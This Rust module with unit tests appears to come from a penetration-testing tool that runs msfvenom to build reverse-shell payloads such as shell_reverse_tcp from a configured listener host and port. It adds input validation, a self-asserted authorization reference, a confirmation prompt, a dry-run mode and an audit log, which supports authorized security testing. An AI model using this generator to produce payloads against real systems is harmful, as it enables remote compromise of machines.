use crate::scan::parse_cidr;
use crate::util::{append_audit_chained, check_audit_writable, esc, now_utc, sha256_of};
use std::collections::HashMap;
use std::env;
use std::fs::{self, File, OpenOptions};
use std::io::Write;
use std::net::IpAddr;
use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::atomic::{AtomicU64, Ordering};
use std::time::{SystemTime, UNIX_EPOCH};

const ALLOWED_CFG_KEYS: &[&str] = &[
    "payload.payload",
    "payload",
    "payload.format",
    "format",
    "payload.arch",
    "arch",
    "payload.platform",
    "platform",
    "encoder.name",
    "encoder",
    "encoder.iterations",
    "iterations",
    "lhost.address",
    "lhost",
    "lhost.port",
    "lport",
    "audit.authorization_ref",
    "authorization_ref",
    "audit.log_path",
    "output.path",
    "output",
    "output.name_template",
];

struct AuditEvent {
    ts: String,
    operator: String,
    action: String,
    success: bool,
    target_cidr: String,
    authorization_ref: String,
    payload: String,
    format: Option<String>,
    lhost: Option<String>,
    lport: Option<u16>,
    output_file: Option<String>,
    output_sha256: Option<String>,
    error: Option<String>,
}

impl AuditEvent {
    fn to_json(&self) -> String {
        let mut s = format!(
            "{{\"ts\":\"{}\",\"operator\":\"{}\",\"action\":\"{}\",\"success\":{},\"target_cidr\":\"{}\",\"authorization_ref\":\"{}\",\"auth_ref_verified\":false,\"payload\":\"{}\"",
            esc(&self.ts),
            esc(&self.operator),
            esc(&self.action),
            self.success,
            esc(&self.target_cidr),
            esc(&self.authorization_ref),
            esc(&self.payload)
        );
        if let Some(v) = &self.format {
            s.push_str(&format!(",\"format\":\"{}\"", esc(v)));
        }
        if let Some(v) = &self.lhost {
            s.push_str(&format!(",\"lhost\":\"{}\"", esc(v)));
        }
        if let Some(v) = self.lport {
            s.push_str(&format!(",\"lport\":{v}"));
        }
        if let Some(v) = &self.output_file {
            s.push_str(&format!(",\"output_file\":\"{}\"", esc(v)));
        }
        if let Some(v) = &self.output_sha256 {
            s.push_str(&format!(",\"output_sha256\":\"{}\"", esc(v)));
        }
        if let Some(v) = &self.error {
            s.push_str(&format!(",\"error\":\"{}\"", esc(v)));
        }
        s.push('}');
        s
    }
}

struct TempGuard {
    path: PathBuf,
    armed: bool,
}

impl TempGuard {
    fn new(path: PathBuf) -> Self {
        Self { path, armed: true }
    }

    fn disarm(&mut self) {
        self.armed = false;
    }
}

impl Drop for TempGuard {
    fn drop(&mut self) {
        if self.armed {
            let _ = fs::remove_file(&self.path);
        }
    }
}

fn cfg_get(m: &HashMap<String, String>, ks: &[&str]) -> Option<String> {
    for k in ks {
        if let Some(v) = m.get(*k) {
            if !v.trim().is_empty() {
                return Some(v.clone());
            }
        }
    }
    None
}

fn strip_inline_comment(s: &str) -> String {
    let mut in_single = false;
    let mut in_double = false;
    let mut escaped = false;
    let mut out = String::with_capacity(s.len());
    for c in s.chars() {
        if escaped {
            out.push(c);
            escaped = false;
            continue;
        }
        if c == '\\' && (in_single || in_double) {
            out.push(c);
            escaped = true;
            continue;
        }
        match c {
            '"' if !in_single => {
                in_double = !in_double;
                out.push(c);
            }
            '\'' if !in_double => {
                in_single = !in_single;
                out.push(c);
            }
            '#' | ';' if !in_single && !in_double => break,
            _ => out.push(c),
        }
    }
    out.trim_end().to_string()
}

fn unquote_value(raw: &str, line_no: usize) -> Result<String, String> {
    let t = raw.trim();
    if let Some(first) = t.chars().next() {
        if first == '"' || first == '\'' {
            let mut chars = t.chars();
            chars.next();
            let mut out = String::new();
            let mut closed = false;
            while let Some(c) = chars.next() {
                if c == '\\' {
                    let next = chars
                        .next()
                        .ok_or_else(|| format!("line {line_no}: trailing escape in value"))?;
                    match next {
                        '\\' => out.push('\\'),
                        '"' => out.push('"'),
                        '\'' => out.push('\''),
                        'n' => out.push('\n'),
                        'r' => out.push('\r'),
                        't' => out.push('\t'),
                        other => {
                            return Err(format!("line {line_no}: unsupported escape '\\{other}'"));
                        }
                    }
                } else if c == first {
                    closed = true;
                    break;
                } else {
                    out.push(c);
                }
            }
            if !closed {
                return Err(format!("line {line_no}: unclosed quote in value"));
            }
            if chars.any(|c| !c.is_whitespace()) {
                return Err(format!(
                    "line {line_no}: unexpected trailing characters after closing quote"
                ));
            }
            return Ok(out);
        }
    }
    Ok(t.to_string())
}

fn is_valid_key_name(s: &str) -> bool {
    !s.is_empty()
        && s.bytes()
            .all(|b| b.is_ascii_alphanumeric() || b == b'_' || b == b'-')
}

fn parse_cfg_str(text: &str) -> Result<HashMap<String, String>, String> {
    let text = text.strip_prefix('\u{feff}').unwrap_or(text);
    let mut map = HashMap::new();
    let mut sec = String::new();
    for (idx, raw_line) in text.lines().enumerate() {
        let line_no = idx + 1;
        let trimmed = raw_line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') || trimmed.starts_with(';') {
            continue;
        }
        let l = strip_inline_comment(trimmed);
        if l.is_empty() {
            continue;
        }
        if l.starts_with('[') {
            if !l.ends_with(']') {
                return Err(format!("line {line_no}: unclosed section header '{l}'"));
            }
            let name = l[1..l.len() - 1].trim();
            if !is_valid_key_name(name) {
                return Err(format!("line {line_no}: invalid section name '{name}'"));
            }
            sec = name.into();
            continue;
        }
        let (k, v) = l
            .split_once('=')
            .ok_or_else(|| format!("line {line_no}: malformed entry (expected key = value)"))?;
        let key = k.trim();
        if !is_valid_key_name(key) {
            return Err(format!("line {line_no}: invalid key '{key}'"));
        }
        let full = if sec.is_empty() {
            key.to_string()
        } else {
            format!("{sec}.{key}")
        };
        if !ALLOWED_CFG_KEYS.contains(&full.as_str()) {
            return Err(format!("line {line_no}: unknown config key '{full}'"));
        }
        if map.contains_key(&full) {
            return Err(format!("line {line_no}: duplicate config key '{full}'"));
        }
        let val = unquote_value(v, line_no)?;
        map.insert(full, val);
    }
    Ok(map)
}

fn parse_cfg(p: &str) -> Result<HashMap<String, String>, String> {
    let text = fs::read_to_string(p).map_err(|e| format!("read {p}: {e}"))?;
    parse_cfg_str(&text).map_err(|e| format!("{p}: {e}"))
}

fn validate_token(name: &str, val: &str) -> Result<(), String> {
    if val.is_empty() {
        return Err(format!("{name} must not be empty"));
    }
    if val.starts_with('-') {
        return Err(format!("{name} '{val}' must not start with '-'"));
    }
    if val.contains("..") {
        return Err(format!("{name} '{val}' must not contain '..'"));
    }
    if !val
        .bytes()
        .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'.' | b'/' | b'-'))
    {
        return Err(format!("{name} '{val}' contains disallowed characters"));
    }
    Ok(())
}

fn validate_format(fmt: &str) -> Result<(), String> {
    if fmt.is_empty() {
        return Err("format must not be empty".into());
    }
    if fmt.starts_with('-') {
        return Err(format!("format '{fmt}' must not start with '-'"));
    }
    if fmt.contains('/') || fmt.contains('\\') || fmt.contains("..") {
        return Err(format!("format '{fmt}' must not contain path separators or '..'"));
    }
    if !fmt
        .bytes()
        .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'-'))
    {
        return Err(format!("format '{fmt}' contains disallowed characters"));
    }
    Ok(())
}

fn validate_lhost(host: &str) -> Result<(), String> {
    if host.is_empty() {
        return Err("lhost must not be empty".into());
    }
    if host.starts_with('-') {
        return Err(format!("lhost '{host}' must not start with '-'"));
    }
    if host.parse::<IpAddr>().is_ok() {
        return Ok(());
    }
    if host.len() > 253 || host.starts_with('.') || host.ends_with('.') {
        return Err(format!("lhost '{host}' is not a valid IP or hostname"));
    }
    for label in host.split('.') {
        if label.is_empty()
            || label.len() > 63
            || label.starts_with('-')
            || label.ends_with('-')
            || !label
                .bytes()
                .all(|b| b.is_ascii_alphanumeric() || b == b'-')
        {
            return Err(format!("lhost '{host}' is not a valid IP or hostname"));
        }
    }
    Ok(())
}

fn validate_port_str(s: &str, name: &str) -> Result<u16, String> {
    if s.is_empty() || !s.bytes().all(|b| b.is_ascii_digit()) {
        return Err(format!("{name} must be 1..65535"));
    }
    let p: u16 = s.parse().map_err(|_| format!("{name} must be 1..65535"))?;
    if p == 0 {
        return Err(format!("{name} must be non-zero"));
    }
    Ok(p)
}

fn validate_iterations(s: &str) -> Result<u32, String> {
    if s.is_empty() || !s.bytes().all(|b| b.is_ascii_digit()) {
        return Err(format!("iterations '{s}' must be a positive integer"));
    }
    let n: u32 = s
        .parse()
        .map_err(|_| format!("iterations '{s}' out of range"))?;
    if n == 0 || n > 1000 {
        return Err(format!("iterations {n} out of range (must be 1..=1000)"));
    }
    Ok(n)
}

fn resolve_auth_ref(
    cli: Option<String>,
    env_val: Option<String>,
    cfg: &HashMap<String, String>,
) -> Option<String> {
    cli.filter(|v| !v.trim().is_empty())
        .or_else(|| env_val.filter(|v| !v.trim().is_empty()))
        .or_else(|| cfg_get(cfg, &["audit.authorization_ref", "authorization_ref"]))
}

fn unique_temp_path(target_path: &Path) -> Result<(PathBuf, File), String> {
    static TMP_SEQ: AtomicU64 = AtomicU64::new(0);
    let parent = match target_path.parent() {
        Some(p) if !p.as_os_str().is_empty() => p.to_path_buf(),
        _ => PathBuf::from("."),
    };
    if !parent.as_os_str().is_empty() && parent != Path::new(".") {
        fs::create_dir_all(&parent)
            .map_err(|e| format!("create output dir '{}': {e}", parent.display()))?;
    }
    let pid = std::process::id();
    for _ in 0..32 {
        let nanos = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .map(|d| d.as_nanos())
            .unwrap_or(0);
        let seq = TMP_SEQ.fetch_add(1, Ordering::Relaxed);
        let candidate = parent.join(format!(".wscn_tmp_{pid}_{nanos}_{seq}"));
        let mut opts = OpenOptions::new();
        opts.write(true).create_new(true);
        #[cfg(unix)]
        {
            use std::os::unix::fs::OpenOptionsExt;
            opts.mode(0o600);
        }
        match opts.open(&candidate) {
            Ok(f) => return Ok((candidate, f)),
            Err(e) if e.kind() == std::io::ErrorKind::AlreadyExists => continue,
            Err(e) => {
                return Err(format!(
                    "create temp file '{}': {e}",
                    candidate.display()
                ));
            }
        }
    }
    Err("failed to allocate unique temp file after 32 attempts".into())
}

fn record_failure_and_err(log_p: &str, event: &AuditEvent, orig_err: String) -> String {
    match append_audit_chained(log_p, &event.to_json()) {
        Ok(()) => orig_err,
        Err(ae) => format!("{orig_err} (audit log write failed for '{log_p}': {ae})"),
    }
}

fn validate_output_path(out_raw: &str) -> Result<(), String> {
    if out_raw.trim().is_empty() || out_raw.contains('\0') {
        return Err("output path must not be empty or contain NUL".into());
    }
    if out_raw.chars().any(|c| c.is_control()) {
        return Err("output path must not contain control characters".into());
    }
    let p = Path::new(out_raw);
    if let Some(parent) = p.parent() {
        if parent.to_string_lossy().contains("{sha8}") {
            return Err("{sha8} placeholder is only allowed in the file name, not directory path".into());
        }
    }
    Ok(())
}

fn place_file_atomic(work_path: &Path, final_path: &Path, overwrite: bool) -> Result<(), String> {
    if work_path == final_path {
        return Ok(());
    }
    // fsync temp file before publishing so bytes are durable on disk.
    if let Ok(f) = File::open(work_path) {
        f.sync_all()
            .map_err(|e| format!("sync temp file '{}': {e}", work_path.display()))?;
    }
    if overwrite {
        fs::rename(work_path, final_path)
            .map_err(|e| format!("rename to '{}': {e}", final_path.display()))
    } else {
        // Atomic no-clobber on Unix: hard_link fails with AlreadyExists without overwriting.
        fs::hard_link(work_path, final_path).map_err(|e| {
            if e.kind() == std::io::ErrorKind::AlreadyExists {
                format!(
                    "output '{}' already exists (refusing to overwrite; pass --overwrite to replace)",
                    final_path.display()
                )
            } else {
                format!("publish to '{}': {e}", final_path.display())
            }
        })?;
        let _ = fs::remove_file(work_path);
        Ok(())
    }
}

#[cfg(test)]
fn finalize_output(
    out_raw: &str,
    work_path: &Path,
    log_p: &str,
    event: AuditEvent,
) -> Result<(String, String), String> {
    finalize_output_with_mode(out_raw, work_path, log_p, event, false)
}

fn finalize_output_with_mode(
    out_raw: &str,
    work_path: &Path,
    log_p: &str,
    mut event: AuditEvent,
    overwrite: bool,
) -> Result<(String, String), String> {
    let work_str = work_path.to_string_lossy().into_owned();
    let sha = match sha256_of(&work_str) {
        Ok(h) => h,
        Err(e) => {
            event.success = false;
            event.error = Some(format!("sha256 failed: {e}"));
            return Err(record_failure_and_err(
                log_p,
                &event,
                format!("sha256 failed: {e}"),
            ));
        }
    };
    let sha8 = &sha[..8];
    let final_p = if out_raw.contains("{sha8}") {
        out_raw.replace("{sha8}", sha8)
    } else {
        out_raw.to_string()
    };
    let final_path = Path::new(&final_p);
    if final_path != work_path {
        if let Some(parent) = final_path.parent() {
            if !parent.as_os_str().is_empty() {
                if let Err(e) = fs::create_dir_all(parent) {
                    event.success = false;
                    event.error = Some(format!("create output dir '{}': {e}", parent.display()));
                    return Err(record_failure_and_err(
                        log_p,
                        &event,
                        format!("create output dir '{}': {e}", parent.display()),
                    ));
                }
            }
        }
        if let Err(e) = place_file_atomic(work_path, final_path, overwrite) {
            event.success = false;
            event.error = Some(e.clone());
            return Err(record_failure_and_err(log_p, &event, e));
        }
    }
    event.success = true;
    event.output_file = Some(final_p.clone());
    event.output_sha256 = Some(sha.clone());
    append_audit_chained(log_p, &event.to_json())?;
    Ok((final_p, sha))
}

fn next_arg(args: &[String], i: &mut usize, name: &str) -> Result<String, String> {
    *i += 1;
    args.get(*i)
        .cloned()
        .ok_or_else(|| format!("missing {name}"))
}

pub fn payload(args: &[String]) -> Result<(), String> {
    let (mut cfg_path, mut cli_p) = (None::<String>, None::<String>);
    let (mut cli_fmt, mut cli_arch, mut cli_plat) =
        (None::<String>, None::<String>, None::<String>);
    let (mut cli_lh, mut cli_lp, mut cli_enc, mut cli_it) = (
        None::<String>,
        None::<String>,
        None::<String>,
        None::<String>,
    );
    let (mut out_flag, mut t_cidr, mut auth_f, mut oper, mut log_f) = (
        None::<String>,
        None::<String>,
        None::<String>,
        None::<String>,
        None::<String>,
    );
    let (mut yes, mut dry, mut overwrite) = (false, false, false);
    let mut i = 0;
    while i < args.len() {
        match args[i].as_str() {
            "--auto" | "--from-stdin" => {
                return Err(format!("{} rejected: payload is explicit-only", args[i]));
            }
            "--config" => cfg_path = Some(next_arg(args, &mut i, "--config")?),
            "--payload" => cli_p = Some(next_arg(args, &mut i, "--payload")?),
            "--format" => cli_fmt = Some(next_arg(args, &mut i, "--format")?),
            "--arch" => cli_arch = Some(next_arg(args, &mut i, "--arch")?),
            "--platform" => cli_plat = Some(next_arg(args, &mut i, "--platform")?),
            "--lhost" => cli_lh = Some(next_arg(args, &mut i, "--lhost")?),
            "--lport" => cli_lp = Some(next_arg(args, &mut i, "--lport")?),
            "--encoder" => cli_enc = Some(next_arg(args, &mut i, "--encoder")?),
            "--iterations" => cli_it = Some(next_arg(args, &mut i, "--iterations")?),
            "--out" => out_flag = Some(next_arg(args, &mut i, "--out")?),
            "--target-cidr" => t_cidr = Some(next_arg(args, &mut i, "--target-cidr")?),
            "--auth-ref" => auth_f = Some(next_arg(args, &mut i, "--auth-ref")?),
            "--operator" => oper = Some(next_arg(args, &mut i, "--operator")?),
            "--log" => log_f = Some(next_arg(args, &mut i, "--log")?),
            "--overwrite" => overwrite = true,
            "--yes" => yes = true,
            "--dry-run" => dry = true,
            o => return Err(format!("unknown payload arg '{o}'")),
        }
        i += 1;
    }
    let mut cfg = HashMap::new();
    if let Some(p) = &cfg_path {
        cfg = parse_cfg(p)?;
        if cli_p.is_some()
            || cli_fmt.is_some()
            || cli_arch.is_some()
            || cli_plat.is_some()
            || cli_lh.is_some()
            || cli_lp.is_some()
            || cli_enc.is_some()
            || cli_it.is_some()
        {
            return Err("with --config, payload params must come from config".into());
        }
    }
    let pname = cli_p
        .or_else(|| cfg_get(&cfg, &["payload.payload", "payload"]))
        .ok_or("missing payload")?;
    validate_token("payload", &pname)?;
    let fmt = cli_fmt
        .or_else(|| cfg_get(&cfg, &["payload.format", "format"]))
        .unwrap_or_else(|| "raw".into());
    validate_format(&fmt)?;
    let arch = cli_arch.or_else(|| cfg_get(&cfg, &["payload.arch", "arch"]));
    if let Some(a) = &arch {
        validate_token("arch", a)?;
    }
    let plat = cli_plat.or_else(|| cfg_get(&cfg, &["payload.platform", "platform"]));
    if let Some(p) = &plat {
        validate_token("platform", p)?;
    }
    let enc = cli_enc.or_else(|| cfg_get(&cfg, &["encoder.name", "encoder"]));
    if let Some(e) = &enc {
        validate_token("encoder", e)?;
    }
    let iters = cli_it.or_else(|| cfg_get(&cfg, &["encoder.iterations", "iterations"]));
    let iters_n = match &iters {
        Some(x) => Some(validate_iterations(x)?),
        None => None,
    };
    let lhost = cli_lh
        .or_else(|| cfg_get(&cfg, &["lhost.address", "lhost"]))
        .ok_or("missing lhost")?;
    validate_lhost(&lhost)?;
    let lport_s = cli_lp
        .or_else(|| cfg_get(&cfg, &["lhost.port", "lport"]))
        .ok_or("missing lport")?;
    let lport = validate_port_str(&lport_s, "lport")?;
    let target = t_cidr.ok_or("--target-cidr required (never from scan)")?;
    let _ = parse_cidr(&target)?;
    let auth = resolve_auth_ref(auth_f, env::var("WSCN_AUTH_REF").ok(), &cfg)
        .ok_or("authorization_ref required (--auth-ref/WSCN_AUTH_REF/config)")?;
    if auth.chars().any(|c| c.is_control()) {
        return Err("authorization_ref must not contain control characters".into());
    }
    let oper = oper
        .or_else(|| env::var("USER").ok())
        .unwrap_or_else(|| "unknown".into());
    let ts = now_utc()?;
    let tsc = ts.replace('-', "").replace(':', "");
    let out_raw = out_flag
        .or_else(|| cfg_get(&cfg, &["output.path", "output"]))
        .or_else(|| cfg_get(&cfg, &["output.name_template"]).map(|t| t.replace("{timestamp}", &tsc)))
        .unwrap_or_else(|| format!("payload_{tsc}.{fmt}"));
    validate_output_path(&out_raw)?;
    let log_p = log_f
        .or_else(|| cfg_get(&cfg, &["audit.log_path"]))
        .unwrap_or_else(|| "~/.local/state/wscn/audit.log".into());

    println!(
        "About to generate:\n  payload : {pname}\n  lhost   : {lhost}:{lport}\n  target  : {target}\n  auth ref: {auth} (self-asserted, not externally verified)\n  out     : {out_raw} (overwrite={overwrite})"
    );
    if dry {
        let mut s = format!(
            "msfvenom -p {pname} LHOST={lhost} LPORT={lport} -f {fmt} -o <temp->{out_raw}>"
        );
        if let Some(a) = &arch {
            s.push_str(&format!(" -a {a}"));
        }
        if let Some(p) = &plat {
            s.push_str(&format!(" --platform {p}"));
        }
        if let Some(e) = &enc {
            s.push_str(&format!(" -e {e}"));
        }
        if let Some(x) = iters_n {
            s.push_str(&format!(" -i {x}"));
        }
        println!("DRY-RUN: {s}");
        return Ok(());
    }

    // Fail fast if audit log directory/file cannot be written before running msfvenom.
    let _ = check_audit_writable(&log_p)?;

    if !yes {
        print!("Proceed? [y/N] ");
        let _ = std::io::stdout().flush();
        let mut line = String::new();
        std::io::stdin()
            .read_line(&mut line)
            .map_err(|e| format!("stdin: {e}"))?;
        let a = line.trim().to_ascii_lowercase();
        if a != "y" && a != "yes" {
            return Err("aborted".into());
        }
    }

    let (temp_path, temp_file) = unique_temp_path(Path::new(&out_raw))?;
    drop(temp_file);
    let mut guard = TempGuard::new(temp_path.clone());
    let temp_str = temp_path.to_string_lossy().into_owned();

    let base_event = AuditEvent {
        ts,
        operator: oper,
        action: "payload.generate".into(),
        success: false,
        target_cidr: target,
        authorization_ref: auth,
        payload: pname.clone(),
        format: Some(fmt.clone()),
        lhost: Some(lhost.clone()),
        lport: Some(lport),
        output_file: None,
        output_sha256: None,
        error: None,
    };

    let mut cmd = Command::new("msfvenom");
    cmd.arg("-p")
        .arg(&pname)
        .arg(format!("LHOST={lhost}"))
        .arg(format!("LPORT={lport}"))
        .arg("-f")
        .arg(&fmt)
        .arg("-o")
        .arg(&temp_str);
    if let Some(a) = &arch {
        cmd.arg("-a").arg(a);
    }
    if let Some(p) = &plat {
        cmd.arg("--platform").arg(p);
    }
    if let Some(e) = &enc {
        cmd.arg("-e").arg(e);
    }
    if let Some(x) = iters_n {
        cmd.arg("-i").arg(x.to_string());
    }

    let output = match cmd.output() {
        Ok(o) => o,
        Err(e) => {
            let mut ev = base_event;
            ev.error = Some(format!("spawn msfvenom: {e}"));
            return Err(record_failure_and_err(
                &log_p,
                &ev,
                format!("spawn msfvenom: {e}"),
            ));
        }
    };
    if !output.status.success() {
        let errt = String::from_utf8_lossy(&output.stderr).trim().to_string();
        let msg = format!("msfvenom failed: {errt}");
        let mut ev = base_event;
        ev.error = Some(msg.clone());
        return Err(record_failure_and_err(&log_p, &ev, msg));
    }

    let (final_p, sha) =
        finalize_output_with_mode(&out_raw, &temp_path, &log_p, base_event, overwrite)?;
    guard.disarm();
    println!("generated {final_p} sha256={sha}\naudit -> {log_p}");
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::sync::atomic::AtomicUsize;

    fn tmp_dir(label: &str) -> PathBuf {
        static CTR: AtomicUsize = AtomicUsize::new(0);
        let n = CTR.fetch_add(1, Ordering::Relaxed);
        let d = env::temp_dir().join(format!(
            "wscn_payload_test_{}_{}_{}",
            std::process::id(),
            label,
            n
        ));
        let _ = fs::remove_dir_all(&d);
        fs::create_dir_all(&d).unwrap();
        d
    }

    #[test]
    fn parse_cfg_handles_bom_comments_and_escapes() {
        let cfg = "\u{feff}; top comment\n\
[payload] # inline\n\
payload = \"linux/x64/shell_reverse_tcp\" ; inline comment\n\
format = 'elf'\n\
[lhost]\n\
address = 10.0.0.1\n\
port = 4444\n\
[audit]\n\
authorization_ref = \"TICKET #42; ok\\\"yes\"\n";
        let m = parse_cfg_str(cfg).unwrap();
        assert_eq!(m["payload.payload"], "linux/x64/shell_reverse_tcp");
        assert_eq!(m["payload.format"], "elf");
        assert_eq!(m["lhost.address"], "10.0.0.1");
        assert_eq!(m["lhost.port"], "4444");
        assert_eq!(m["audit.authorization_ref"], "TICKET #42; ok\"yes");
    }

    #[test]
    fn parse_cfg_rejects_malformed_duplicate_and_unknown_entries() {
        assert!(parse_cfg_str("[payload\npayload=x\n").unwrap_err().contains("line 1"));
        assert!(parse_cfg_str("[]\n").unwrap_err().contains("line 1"));
        assert!(parse_cfg_str("broken_line\n").unwrap_err().contains("line 1"));
        assert!(parse_cfg_str("=val\n").unwrap_err().contains("line 1"));
        assert!(parse_cfg_str("unknown_key=1\n").unwrap_err().contains("unknown"));
        assert!(parse_cfg_str("format=raw\nformat=elf\n").unwrap_err().contains("duplicate"));
        assert!(parse_cfg_str("format=\"unclosed\n").unwrap_err().contains("unclosed quote"));
    }

    #[test]
    fn parameter_validators_block_injection_and_traversal() {
        assert!(validate_format("elf").is_ok());
        assert!(validate_format("../elf").is_err());
        assert!(validate_format("a/b").is_err());
        assert!(validate_format("-x").is_err());

        assert!(validate_token("payload", "linux/x64/meterpreter/reverse_tcp").is_ok());
        assert!(validate_token("payload", "-p").is_err());
        assert!(validate_token("payload", "../evil").is_err());

        assert!(validate_lhost("192.168.1.10").is_ok());
        assert!(validate_lhost("fd00::1").is_ok());
        assert!(validate_lhost("lab-host.local").is_ok());
        assert!(validate_lhost("-bad").is_err());
        assert!(validate_lhost("bad..host").is_err());

        assert_eq!(validate_port_str("4444", "lport").unwrap(), 4444);
        assert!(validate_port_str("0", "lport").is_err());
        assert!(validate_port_str("+4444", "lport").is_err());

        assert_eq!(validate_iterations("3").unwrap(), 3);
        assert!(validate_iterations("0").is_err());
        assert!(validate_iterations("-1").is_err());
    }

    #[test]
    fn empty_env_auth_ref_falls_back_to_config() {
        let mut cfg = HashMap::new();
        cfg.insert("audit.authorization_ref".into(), "CFG-AUTH-1".into());
        assert_eq!(
            resolve_auth_ref(None, Some("   ".into()), &cfg),
            Some("CFG-AUTH-1".into())
        );
        assert_eq!(
            resolve_auth_ref(Some("CLI-AUTH".into()), Some("ENV-AUTH".into()), &cfg),
            Some("CLI-AUTH".into())
        );
    }

    #[test]
    fn temp_files_are_unique_and_cleaned_up_by_guard() {
        let dir = tmp_dir("tmpguard");
        let target = dir.join("out_{sha8}.bin");
        let (p1, f1) = unique_temp_path(&target).unwrap();
        drop(f1);
        let (p2, f2) = unique_temp_path(&target).unwrap();
        drop(f2);
        assert_ne!(p1, p2);
        assert!(p1.exists() && p2.exists());
        {
            let _g = TempGuard::new(p1.clone());
        }
        assert!(!p1.exists());
        {
            let mut g = TempGuard::new(p2.clone());
            g.disarm();
        }
        assert!(p2.exists());
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn finalize_output_hashes_renames_and_audits_and_reports_failures() {
        let dir = tmp_dir("finalize");
        let log_path = dir.join("audit.log");
        let out_raw = dir.join("art_{sha8}.bin");
        let (tmp_p, mut f) = unique_temp_path(&out_raw).unwrap();
        f.write_all(b"abc").unwrap();
        drop(f);

        let ev = AuditEvent {
            ts: "2026-12-19T12:00:00Z".into(),
            operator: "tester".into(),
            action: "payload.generate".into(),
            success: false,
            target_cidr: "127.0.0.1/32".into(),
            authorization_ref: "REF-1".into(),
            payload: "test/payload".into(),
            format: Some("raw".into()),
            lhost: Some("127.0.0.1".into()),
            lport: Some(4444),
            output_file: None,
            output_sha256: None,
            error: None,
        };
        let (final_p, sha) = finalize_output(
            out_raw.to_str().unwrap(),
            &tmp_p,
            log_path.to_str().unwrap(),
            ev,
        )
        .unwrap();
        assert!(final_p.ends_with("art_ba7816bf.bin"));
        assert!(Path::new(&final_p).exists());
        assert_eq!(
            sha,
            "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"
        );
        let audit_body = fs::read_to_string(&log_path).unwrap();
        assert!(audit_body.contains("\"success\":true"));
        assert!(audit_body.contains(&sha));

        // Failure on missing file must return Err and NOT fabricate 00000000
        let missing = dir.join("does_not_exist.bin");
        let ev2 = AuditEvent {
            ts: "2026-12-19T12:00:01Z".into(),
            operator: "tester".into(),
            action: "payload.generate".into(),
            success: false,
            target_cidr: "127.0.0.1/32".into(),
            authorization_ref: "REF-1".into(),
            payload: "test/payload".into(),
            format: Some("raw".into()),
            lhost: Some("127.0.0.1".into()),
            lport: Some(4444),
            output_file: None,
            output_sha256: None,
            error: None,
        };
        let err = finalize_output(
            out_raw.to_str().unwrap(),
            &missing,
            log_path.to_str().unwrap(),
            ev2,
        )
        .unwrap_err();
        assert!(err.contains("sha256 failed"));
        let audit_body2 = fs::read_to_string(&log_path).unwrap();
        assert!(audit_body2.contains("\"success\":false"));
        assert!(!audit_body2.contains("00000000"));

        // Unwritable audit log error must be surfaced, never swallowed
        let blocker = dir.join("file_blocker");
        fs::write(&blocker, b"x").unwrap();
        let bad_log = blocker.join("audit.log");
        let ev3 = AuditEvent {
            ts: "2026-12-19T12:00:02Z".into(),
            operator: "tester".into(),
            action: "payload.generate".into(),
            success: false,
            target_cidr: "127.0.0.1/32".into(),
            authorization_ref: "REF-1".into(),
            payload: "test/payload".into(),
            format: None,
            lhost: None,
            lport: None,
            output_file: None,
            output_sha256: None,
            error: Some("boom".into()),
        };
        let combined = record_failure_and_err(bad_log.to_str().unwrap(), &ev3, "boom".into());
        assert!(combined.contains("boom"));
        assert!(combined.contains("audit log write failed"));

        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn payload_dry_run_validates_without_running_msfvenom() {
        let args: Vec<String> = [
            "--payload",
            "linux/x64/shell_reverse_tcp",
            "--lhost",
            "127.0.0.1",
            "--lport",
            "4444",
            "--target-cidr",
            "127.0.0.1/32",
            "--auth-ref",
            "TEST-REF",
            "--format",
            "elf",
            "--dry-run",
        ]
        .iter()
        .map(|s| (*s).to_string())
        .collect();
        assert!(payload(&args).is_ok());

        let bad_args: Vec<String> = [
            "--payload",
            "linux/x64/shell_reverse_tcp",
            "--lhost",
            "127.0.0.1",
            "--lport",
            "4444",
            "--target-cidr",
            "127.0.0.1/32",
            "--auth-ref",
            "TEST-REF",
            "--format",
            "../elf",
            "--dry-run",
        ]
        .iter()
        .map(|s| (*s).to_string())
        .collect();
        assert!(payload(&bad_args).is_err());
    }

    #[test]
    fn no_clobber_protects_existing_output_and_overwrite_replaces() {
        let dir = tmp_dir("noclobber");
        let log_path = dir.join("audit.log");
        let out_path = dir.join("existing.bin");
        fs::write(&out_path, b"ORIGINAL").unwrap();

        let (tmp1, mut f1) = unique_temp_path(&out_path).unwrap();
        f1.write_all(b"NEW_DATA").unwrap();
        drop(f1);

        let ev = AuditEvent {
            ts: "2026-12-25T12:00:00Z".into(),
            operator: "tester".into(),
            action: "payload.generate".into(),
            success: false,
            target_cidr: "127.0.0.1/32".into(),
            authorization_ref: "REF-NC".into(),
            payload: "test/payload".into(),
            format: Some("raw".into()),
            lhost: Some("127.0.0.1".into()),
            lport: Some(4444),
            output_file: None,
            output_sha256: None,
            error: None,
        };
        let err = finalize_output(
            out_path.to_str().unwrap(),
            &tmp1,
            log_path.to_str().unwrap(),
            ev,
        )
        .unwrap_err();
        assert!(err.contains("already exists"));
        assert_eq!(fs::read(&out_path).unwrap(), b"ORIGINAL");

        // Explicit overwrite replaces the file
        let ev2 = AuditEvent {
            ts: "2026-12-25T12:00:01Z".into(),
            operator: "tester".into(),
            action: "payload.generate".into(),
            success: false,
            target_cidr: "127.0.0.1/32".into(),
            authorization_ref: "REF-OW".into(),
            payload: "test/payload".into(),
            format: Some("raw".into()),
            lhost: Some("127.0.0.1".into()),
            lport: Some(4444),
            output_file: None,
            output_sha256: None,
            error: None,
        };
        finalize_output_with_mode(
            out_path.to_str().unwrap(),
            &tmp1,
            log_path.to_str().unwrap(),
            ev2,
            true,
        )
        .unwrap();
        assert_eq!(fs::read(&out_path).unwrap(), b"NEW_DATA");

        // Reject {sha8} inside directory path
        assert!(validate_output_path("/tmp/dir_{sha8}/file.bin").is_err());
        assert!(validate_output_path("/tmp/file\nname.bin").is_err());
        assert!(validate_output_path("/tmp/ok_{sha8}.bin").is_ok());

        let _ = fs::remove_dir_all(&dir);
    }
}
